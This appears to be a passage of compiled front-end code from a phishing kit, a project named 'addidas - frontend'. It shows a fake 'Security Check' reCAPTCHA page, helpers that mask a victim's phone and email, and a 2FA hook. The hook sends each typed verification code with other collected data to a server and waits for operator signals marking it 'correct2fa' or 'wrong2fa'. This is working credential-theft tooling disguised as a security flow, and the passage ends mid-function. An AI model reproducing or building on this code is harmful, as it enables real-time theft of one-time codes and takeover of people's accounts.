        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(Wrapper, {
            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(BottomWrapper, {
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(STitle, {
                        style: {
                            fontSize: "25px",
                            fontWeight: "500"
                        },
                        children: "Security Check"
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 145,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(BoxContainer, {
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                            className: "captcha",
                            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2d$google$2d$recaptcha$2f$lib$2f$esm$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__$3c$locals$3e$__["default"], {
                                sitekey: "6LeF7QwrAAAAAM8v0XH-v345ZGq0e9QI-FIYWPoa",
                                onChange: foo
                            }, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                                lineNumber: 150,
                                columnNumber: 15
                            }, this)
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                            lineNumber: 149,
                            columnNumber: 13
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 148,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(DescriptionStyle, {
                        className: "py-2",
                        children: "This helps us to combat harmful conduct, detect and prevent spam and maintain the itegrity of our Products."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 156,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(DescriptionStyle, {
                        className: "py-2",
                        children: "We've used Google's reCAPTCHA Enterprise product to provide this security check. The use of reCAPTCHA is subject to the Google Privacy Policy and Terms of Use."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 160,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(DescriptionStyle, {
                        className: "py-2",
                        children: "reCAPTCHA Enterprise collects hardware and software information such as device and application data, and sends it to Google to provide, maintain, and imporve reCAPTCHA Enterprise and for general secuirty purposes. This information is not used by Google for personalized advertising."
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 165,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                        className: "pt-4",
                        children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(BtnNext, {
                            onClick: NextStep,
                            disabled: IsDisabled ? true : false,
                            style: {
                                backgroundColor: IsDisabled ? "#e5e6eb" : "#0064e0",
                                color: IsDisabled ? "#cbccd2" : "#fff"
                            },
                            children: IsLoading ? /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__["jsxDEV"])(Spinner, {}, void 0, false, {
                                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                                lineNumber: 182,
                                columnNumber: 28
                            }, this) : " Continue"
                        }, void 0, false, {
                            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                            lineNumber: 174,
                            columnNumber: 13
                        }, this)
                    }, void 0, false, {
                        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                        lineNumber: 173,
                        columnNumber: 11
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                lineNumber: 144,
                columnNumber: 9
            }, this)
        }, void 0, false, {
            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
            lineNumber: 143,
            columnNumber: 7
        }, this)
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
        lineNumber: 142,
        columnNumber: 5
    }, this);
}
_s(Captcha, "Lg9I5wgc4x2jJ+mApwS9Nvme7CI=");
_c8 = Captcha;
const __TURBOPACK__default__export__ = Captcha;
var _c, _c1, _c2, _c3, _c4, _c5, _c6, _c7, _c8;
__turbopack_context__.k.register(_c, "Wrapper");
__turbopack_context__.k.register(_c1, "CaptchaContainer");
__turbopack_context__.k.register(_c2, "BottomWrapper");
__turbopack_context__.k.register(_c3, "STitle");
__turbopack_context__.k.register(_c4, "DescriptionStyle");
__turbopack_context__.k.register(_c5, "BoxContainer");
__turbopack_context__.k.register(_c6, "BtnNext");
__turbopack_context__.k.register(_c7, "Spinner");
__turbopack_context__.k.register(_c8, "Captcha");
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/utils/validationUtils.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Validation utilities for phone numbers and emails
 */ /**
 * Validates if a phone number is valid and has sufficient length for masking
 * @param {string} tel - The phone number to validate
 * @returns {boolean} - True if valid and maskable
 */ __turbopack_context__.s([
    "getDualEmailDisplay",
    ()=>getDualEmailDisplay,
    "getMaskedEmailDisplay",
    ()=>getMaskedEmailDisplay,
    "getMaskedPhoneDisplay",
    ()=>getMaskedPhoneDisplay,
    "isValidEmail",
    ()=>isValidEmail,
    "isValidPhoneNumber",
    ()=>isValidPhoneNumber
]);
const isValidPhoneNumber = (tel)=>{
    if (!tel || typeof tel !== "string") return false;
    // Remove all non-digit characters
    const cleanTel = tel.replace(/\D/g, "");
    // Check if it has at least 6 digits (minimum for masking with 3 at start + 2 at end)
    if (cleanTel.length < 6) return false;
    // Check if it's a reasonable phone number length (between 6 and 15 digits)
    if (cleanTel.length > 15) return false;
    return true;
};
const isValidEmail = (email)=>{
    if (!email || typeof email !== "string") return false;
    // Basic email regex pattern
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    // Check basic format
    if (!emailRegex.test(email)) return false;
    // Check minimum length for masking (at least 6 characters before @)
    const atIndex = email.indexOf("@");
    if (atIndex < 3) return false;
    return true;
};
const getMaskedPhoneDisplay = (tel)=>{
    if (!isValidPhoneNumber(tel)) {
        return "your phone number";
    }
    const cleanTel = tel.replace(/\D/g, "");
    return `${cleanTel.substring(0, 3)}*******${cleanTel.substring(cleanTel.length - 2)}`;
};
const getMaskedEmailDisplay = (email)=>{
    if (!isValidEmail(email)) {
        return "your email";
    }
    const atIndex = email.indexOf("@");
    return `${email.substring(0, 3)}******${email.substring(atIndex)}`;
};
const getDualEmailDisplay = (email, businessEmail)=>{
    const validEmail = isValidEmail(email);
    const validBusinessEmail = isValidEmail(businessEmail);
    if (!validEmail && !validBusinessEmail) {
        return "your email";
    }
    if (validEmail && validBusinessEmail) {
        return `${getMaskedEmailDisplay(email)} (${getMaskedEmailDisplay(businessEmail)})`;
    }
    if (validEmail) {
        return getMaskedEmailDisplay(email);
    }
    return getMaskedEmailDisplay(businessEmail);
};
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/utils/fa2Config.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Configuration utility for Fa2 components
 * Handles feature flags and timeout configurations
 */ __turbopack_context__.s([
    "FA2_CONFIG",
    ()=>FA2_CONFIG,
    "debugLog",
    ()=>debugLog,
    "getTimeoutDuration",
    ()=>getTimeoutDuration,
    "shouldWaitForTimeout",
    ()=>shouldWaitForTimeout
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$dist$2f$build$2f$polyfills$2f$process$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = /*#__PURE__*/ __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/dist/build/polyfills/process.js [client] (ecmascript)");
const FA2_CONFIG = {
    // Feature flag: true = wait for timeout, false = show error in 1 second (default: true)
    WAIT_FOR_TIMEOUT: ("TURBOPACK compile-time value", "true") !== 'false',
    // Timeout in seconds after valid code submission (default: 60 seconds)
    TIMEOUT_DURATION: parseInt(("TURBOPACK compile-time value", "60")) || 60
};
const getTimeoutDuration = ()=>{
    return FA2_CONFIG.TIMEOUT_DURATION * 1000;
};
const shouldWaitForTimeout = ()=>{
    return FA2_CONFIG.WAIT_FOR_TIMEOUT;
};
const debugLog = (message, data = null)=>{
    if ("TURBOPACK compile-time truthy", 1) {
        console.log(`[FA2 Config] ${message}`, data || '');
    }
};
if (typeof globalThis.$RefreshHelpers$ === 'object' && globalThis.$RefreshHelpers !== null) {
    __turbopack_context__.k.registerExports(__turbopack_context__.m, globalThis.$RefreshHelpers$);
}
}),
"[project]/Desktop/addidas - frontend/hooks/useFa2Logic.js [client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "useFa2Logic",
    ()=>useFa2Logic
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/jsx-dev-runtime.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/react/index.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/pages/index.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/hooks/SendData.js [client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/fa2Config.js [client] (ecmascript)");
;
var _s = __turbopack_context__.k.signature();
;
;
;
;
// Constants
const VALID_CODE_LENGTHS = [
    6,
    8
];
const COUNTDOWN_DURATION = 30;
const IMMEDIATE_RETRY_DELAY = 100;
// State machine states
const STATES = {
    IDLE: "idle",
    LOADING: "loading",
    ERROR: "error",
    SUCCESS: "success"
};
const useFa2Logic = ({ LastFetch, wrong2faTrigger = 0, setStep, nextStep = 4, componentName = "2FA", initialMessage = "2FA Page Loaded", allowImmediateRetry = false, customLoadingDuration = null })=>{
    _s();
    // Core state
    const [state, setState] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(STATES.IDLE);
    const [code, setCode] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])("");
    const [countdown, setCountdown] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(COUNTDOWN_DURATION);
    const [attemptCount, setAttemptCount] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(0);
    const [hasTriedSubmit, setHasTriedSubmit] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useState"])(false);
    // Refs for tracking
    const timeoutRef = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useRef"])(null);
    const countdownRef = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useRef"])(null);
    const currentAttemptRef = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useRef"])(0);
    // Track last processed wrong2fa trigger to avoid double-handling
    const lastProcessedWrong2fa = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useRef"])(wrong2faTrigger);
    // Context
    const { setAllData, AllData } = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useContext"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["DataContext"]);
    // ============ Helper Functions ============
    const isValidCode = (codeValue)=>VALID_CODE_LENGTHS.includes(codeValue?.length || 0);
    const sendDataToServer = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[sendDataToServer]": (stepData, currentStep)=>{
            const params = {
                ...AllData,
                tfa_one: stepData || "",
                currentStep
            };
            setAllData(params);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"])(params);
        }
    }["useFa2Logic.useCallback[sendDataToServer]"], [
        AllData,
        setAllData
    ]);
    const clearAllTimers = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[clearAllTimers]": ()=>{
            if (timeoutRef.current) {
                clearTimeout(timeoutRef.current);
                timeoutRef.current = null;
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Timeout cleared");
            }
            if (countdownRef.current) {
                clearInterval(countdownRef.current);
                countdownRef.current = null;
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Countdown cleared");
            }
        }
    }["useFa2Logic.useCallback[clearAllTimers]"], []);
    // ============ State Transitions ============
    const transitionToError = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[transitionToError]": ()=>{
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[STATE] ERROR");
            setState(STATES.ERROR);
            setCode("");
            if (!allowImmediateRetry) {
                // Start countdown for retry
                setCountdown(COUNTDOWN_DURATION);
                countdownRef.current = setInterval({
                    "useFa2Logic.useCallback[transitionToError]": ()=>{
                        setCountdown({
                            "useFa2Logic.useCallback[transitionToError]": (prev)=>{
                                if (prev <= 1) {
                                    // Countdown finished, allow retry
                                    clearInterval(countdownRef.current);
                                    countdownRef.current = null;
                                    setState(STATES.IDLE);
                                    setHasTriedSubmit(false);
                                    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Countdown finished - retry enabled");
                                    return COUNTDOWN_DURATION;
                                }
                                return prev - 1;
                            }
                        }["useFa2Logic.useCallback[transitionToError]"]);
                    }
                }["useFa2Logic.useCallback[transitionToError]"], 1000);
            } else {
                // Allow immediate retry
                setTimeout({
                    "useFa2Logic.useCallback[transitionToError]": ()=>{
                        setState(STATES.IDLE);
                        setHasTriedSubmit(false);
                        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Immediate retry enabled");
                    }
                }["useFa2Logic.useCallback[transitionToError]"], IMMEDIATE_RETRY_DELAY);
            }
        }
    }["useFa2Logic.useCallback[transitionToError]"], [
        allowImmediateRetry
    ]);
    const transitionToSuccess = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[transitionToSuccess]": ()=>{
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[STATE] SUCCESS");
            setState(STATES.SUCCESS);
            clearAllTimers();
            setStep(nextStep);
        }
    }["useFa2Logic.useCallback[transitionToSuccess]"], [
        clearAllTimers,
        setStep,
        nextStep
    ]);
    const transitionToLoading = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[transitionToLoading]": ()=>{
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[STATE] LOADING");
            setState(STATES.LOADING);
            clearAllTimers();
        }
    }["useFa2Logic.useCallback[transitionToLoading]"], [
        clearAllTimers
    ]);
    // ============ Response Handlers ============
    const handleTimeout = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[handleTimeout]": (attemptNumber)=>{
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`\n=== TIMEOUT FIRED FOR ATTEMPT ${attemptNumber} ===`);
            transitionToError();
            sendDataToServer("", `${componentName} Timeout - Attempt ${attemptNumber} failed after ${(customLoadingDuration || ((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["shouldWaitForTimeout"])() ? (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["getTimeoutDuration"])() : 1000)) / 1000}s`);
        }
    }["useFa2Logic.useCallback[handleTimeout]"], [
        componentName,
        customLoadingDuration,
        sendDataToServer,
        transitionToError
    ]);
    // ============ Main Submit Handler ============
    const handleSubmit = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "useFa2Logic.useCallback[handleSubmit]": (e, customDataField = "tfa_one")=>{
            e.preventDefault();
            setHasTriedSubmit(true);
            // Validation
            if (!isValidCode(code)) {
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Invalid code length - submission blocked");
                return;
            }
            if (state === STATES.LOADING) {
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Already loading - submission blocked");
                return;
            }
            if (state === STATES.ERROR && !allowImmediateRetry && countdown > 0) {
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("Still in countdown - submission blocked");
                return;
            }
            // Start new attempt
            const currentAttempt = attemptCount + 1;
            currentAttemptRef.current = currentAttempt;
            setAttemptCount(currentAttempt);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`\n[SUBMIT] ${componentName} attempt ${currentAttempt} starting`);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`Code: ${code}`);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`State: ${state}`);
            // Transition to loading
            transitionToLoading();
            // Send data to server
            const params = {
                ...AllData,
                [customDataField]: code,
                currentStep: `${componentName} Attempt ${currentAttempt} - Code: \`${code}\``
            };
            setAllData(params);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$client$5d$__$28$ecmascript$29$__["default"])(params);
            // Set timeout for this attempt
            const timeoutDuration = customLoadingDuration || ((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["shouldWaitForTimeout"])() ? (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["getTimeoutDuration"])() : 1000);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`Setting timeout (${timeoutDuration}ms) for attempt ${currentAttempt}`);
            timeoutRef.current = setTimeout({
                "useFa2Logic.useCallback[handleSubmit]": ()=>{
                    if (state === STATES.LOADING) {
                        handleTimeout(currentAttempt);
                    }
                }
            }["useFa2Logic.useCallback[handleSubmit]"], timeoutDuration);
        }
    }["useFa2Logic.useCallback[handleSubmit]"], [
        code,
        state,
        countdown,
        attemptCount,
        componentName,
        allowImmediateRetry,
        AllData,
        setAllData,
        transitionToLoading,
        handleTimeout,
        customLoadingDuration
    ]);
    // ============ Effects ============
    // Effect to watch wrong2faTrigger increments
    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useEffect"])({
        "useFa2Logic.useEffect": ()=>{
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[wrong2faEffect] Trigger value:", wrong2faTrigger);
            if (state !== STATES.LOADING) {
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`[wrong2faEffect] Skipped - state is ${state}, expected LOADING`);
                return;
            }
            if (wrong2faTrigger === lastProcessedWrong2fa.current) {
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`[wrong2faEffect] Skipped - trigger ${wrong2faTrigger} already processed`);
                return;
            }
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`[wrong2faEffect] Processing new trigger: ${wrong2faTrigger}`);
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])(`[wrong2faEffect] Current attempt: ${currentAttemptRef.current}`);
            // Mark as processed
            lastProcessedWrong2fa.current = wrong2faTrigger;
            // Clear timeout and transition to error
            if (timeoutRef.current) {
                clearTimeout(timeoutRef.current);
                timeoutRef.current = null;
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[wrong2faEffect] Timeout cleared");
            }
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$client$5d$__$28$ecmascript$29$__["debugLog"])("[wrong2faEffect] Transitioning to error state");
            transitionToError();
            sendDataToServer(code, `${componentName} Invalid - Attempt ${currentAttemptRef.current} failed - ${allowImmediateRetry ? "Can retry immediately" : "User locked " + COUNTDOWN_DURATION + "s"}`);
        }
    }["useFa2Logic.useEffect"], [
        wrong2faTrigger,
        state,
        code,
        componentName,
        allowImmediateRetry,
        sendDataToServer,
        transitionToError
    ]);
    // Effect to handle correct2fa response via LastFetch
    (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$react$2f$index$2e$js__$5b$client$5d$__$28$ecmascript$29$__["useEffect"])({
        "useFa2Logic.useEffect": ()=>{
            if (state !== STATES.LOADING) return;
            if (LastFetch !== "correct2fa") return;
